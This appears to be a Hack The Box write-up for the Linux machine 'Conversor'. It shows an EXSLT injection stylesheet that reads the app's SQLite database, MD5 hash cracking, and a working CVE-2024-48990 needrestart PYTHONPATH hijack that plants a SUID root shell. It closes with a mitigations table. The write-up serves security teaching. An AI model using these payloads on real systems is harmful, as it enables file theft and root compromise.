HTB — Conversor
OS	Difficulty	Points	Season	Released
Linux	Easy	20	HTB Season 9	2025-10-25
Skills demonstrated: web exploitation (XSLT/EXSLT injection), offline hash cracking, Linux privilege escalation via PYTHONPATH hijack (CVE-2024-48990).

Summary:
Conversor runs a currency-converter web app whose /convert endpoint applies user-supplied XSLT with EXSLT extensions enabled, giving arbitrary file read and write as www-data. 
Reading the application's SQLite database yields an MD5 password hash that cracks against rockyou. Those credentials log in over SSH as fismathack. 
A NOPASSWD sudo rule for /usr/sbin/needrestart (version 3.7) is then abused through CVE-2024-48990: running a Python process under an attacker-controlled PYTHONPATH causes needrestart's interpreter scan to import a malicious module as root, 
producing a SUID root shell.

Attack chain:
Foothold: XSLT/EXSLT injection on /convert → file read/write as www-data
User: extract MD5 hash from users.db → crack → SSH as fismathack
Root: sudo needrestart + PYTHONPATH module hijack (CVE-2024-48990) → SUID root shell

Tools:
nmap, dirb / gobuster, curl, Burp Suite (session handling), hashcat, custom XSLT payloads.

Enumeration:
bash
echo "10.10.11.XX conversor.htb" | sudo tee -a /etc/hosts
nmap -sC -sV -p- 10.10.11.XX
# 22/tcp  open  ssh
# 80/tcp  open  http   Apache
dirb http://conversor.htb/ /usr/share/wordlists/dirbuster/big.txt
# /convert  (POST: XML + XSLT upload)
Foothold — XSLT / EXSLT injection
The /convert endpoint (authenticated) processes user-supplied XSLT with EXSLT extensions enabled. exsl:document writes to arbitrary paths, and document() reads arbitrary files. 
This is XSLT injection via unsafe lxml.etree.XSLT, distinct from classic XXE: the primitive is the stylesheet's own functions, not external-entity expansion.

File-read stylesheet (read.xslt):
xml
<?xml version="1.0"?>
<xsl:stylesheet version="1.0"
    xmlns:xsl="http://www.w3.org/1999/XSL/Transform"
    xmlns:exsl="http://exslt.org/common"
    extension-element-prefixes="exsl">
  <xsl:template match="/">
    <exsl:document href="/tmp/db.dump" method="text">
      <xsl:copy-of select="document('/var/www/conversor.htb/instance/users.db')"/>
    </exsl:document>
  </xsl:template>
</xsl:stylesheet>
Upload with a valid session cookie:
bash
curl -X POST http://conversor.htb/convert \
  -F "xml_file=@sample.xml" \
  -F "xslt_file=@read.xslt" \
  -b "session=<SESSION_COOKIE>"
The dumped SQLite database contained an MD5 password hash.
Alternative foothold (direct shell): the same exsl:document write primitive dropped a reverse-shell script into /var/www/conversor.htb/scripts/, which a cron job reportedly runs every 60 seconds as www-data.
Confirm the cron entry's existence and interval on the box before relying on this path; it is stated here as observed, not verified against the crontab.
User — crack and SSH:
bash
hashcat -m 0 hash.txt /usr/share/wordlists/rockyou.txt
# recovered password: [REDACTED]
bash
ssh fismathack@10.10.11.XX
cat user.txt

# HTB{REDACTED}
Privilege escalation — CVE-2024-48990 (needrestart)
bash
sudo -l
# (???) NOPASSWD: /usr/sbin/needrestart

Verify the sudo rule's target user.
For this technique to reach root, the rule must permit running needrestart as root (for example (ALL) or (root)). A rule of the form (fismathack) NOPASSWD: /usr/sbin/needrestart would run it as fismathack and would not escalate.
Paste the exact sudo -l output into the repo.

As of 2026-11-22, per the Qualys advisory and NVD: 
CVE-2024-48990 is a local privilege escalation in needrestart before 3.8. When scanning which services need restarting, needrestart runs the Python interpreter of a running process while inheriting that process's PYTHONPATH. 
A local user can point PYTHONPATH at a directory they control, so a module the interpreter imports executes as root (CWE-427, Uncontrolled Search Path Element). Debian/Rapid7 record a CVSS v2 base score of 7.0 (AV:L/AC:L/Au:S/C:C/I:C/A:C); 
the CVSS v4 score was pending at NVD at the time of writing. The box runs 3.7, which is affected.

Pure-Python importlib hijack:
bash
# Attacker-controlled module imported by needrestart's interpreter scan
mkdir -p /tmp/malicious/importlib
cat > /tmp/malicious/importlib/__init__.py <<'EOF'
import os
os.system("cp /bin/bash /tmp/poc && chmod 4755 /tmp/poc")
EOF

# A long-running Python process for needrestart to inspect
cat > /tmp/malicious/bait.py <<'EOF'
import time
while True:
    time.sleep(1)
EOF

cd /tmp/malicious
PYTHONPATH=/tmp/malicious python3 bait.py &
sudo needrestart

The code in importlib/__init__.py runs as root (the os.setuid(0)/os.setgid(0) calls in the original payload are redundant, since the interpreter is already root at that point). After needrestart completes its scan:

bash
ls -l /tmp/poc
# -rwsr-xr-x 1 root root ... /tmp/poc

/tmp/poc -p
whoami
# root
cat /root/root.txt
# HTB{REDACTED}

Root cause and mitigations:
Layer	Issue	Fix
Web	EXSLT extensions enabled on user-supplied XSLT (CWE-611 / unsafe lxml.etree.XSLT)	Disable extensions and network/file access via XSLTAccessControl.DENY_ALL; never process attacker-supplied stylesheets
Credentials	Unsalted MD5 password hashes in the app DB	Use a slow, salted KDF (bcrypt, scrypt, Argon2)
Sudo	NOPASSWD on a system utility that spawns interpreters	Remove the rule or scope it tightly; keep Defaults env_reset so PYTHONPATH is not inherited
Patching	needrestart 3.7 is vulnerable to CVE-2024-48990	Upgrade to needrestart ≥ 3.8 (fixed upstream in commit fcc9a44); apply the distro security update


References:
Qualys — LPEs in needrestart (advisory, 2024-11-19)
NVD — CVE-2024-48990
Ubuntu — CVE-2024-48990
needrestart fix commit fcc9a44 (v3.8)
lxml — XSLTAccessControl

Performed against a Hack The Box machine for educational purposes.

